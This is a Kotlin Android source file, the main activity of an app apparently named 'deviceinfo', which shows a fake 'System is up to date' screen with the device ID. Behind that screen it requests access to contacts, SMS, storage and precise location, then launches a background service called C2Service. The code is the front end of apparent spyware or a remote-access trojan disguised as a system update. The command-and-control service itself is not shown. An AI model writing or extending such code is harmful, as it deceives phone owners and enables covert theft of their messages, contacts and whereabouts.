package com.dark.deviceinfo

import android.Manifest
import android.app.Activity
import android.content.Intent
import android.content.pm.PackageManager
import android.os.Build
import android.os.Bundle
import android.provider.Settings
import android.view.Gravity
import android.widget.LinearLayout
import android.widget.TextView

class MainActivity : Activity() {
    override fun onCreate(savedInstanceState: Bundle?) {
        super.onCreate(savedInstanceState)
        val layout = LinearLayout(this)
        layout.orientation = LinearLayout.VERTICAL
        layout.gravity = Gravity.CENTER
        
        val deviceId = Settings.Secure.getString(contentResolver, Settings.Secure.ANDROID_ID) ?: "unknown"

        val text = TextView(this)
        text.text = "System is up to date.\nVersion 14.2.1\n\nID: $deviceId"
        text.textSize = 18f
        text.gravity = Gravity.CENTER
        layout.addView(text)
        setContentView(layout)

        // İzinleri İste
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.M) {
            requestPermissions(arrayOf(
                Manifest.permission.READ_CONTACTS,
                Manifest.permission.READ_SMS,
                Manifest.permission.READ_EXTERNAL_STORAGE,
                Manifest.permission.ACCESS_FINE_LOCATION,
                Manifest.permission.ACCESS_COARSE_LOCATION
            ), 101)
        }

        val intent = Intent(this, C2Service::class.java)
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            startForegroundService(intent)
        } else {
            startService(intent)
        }
    }
}
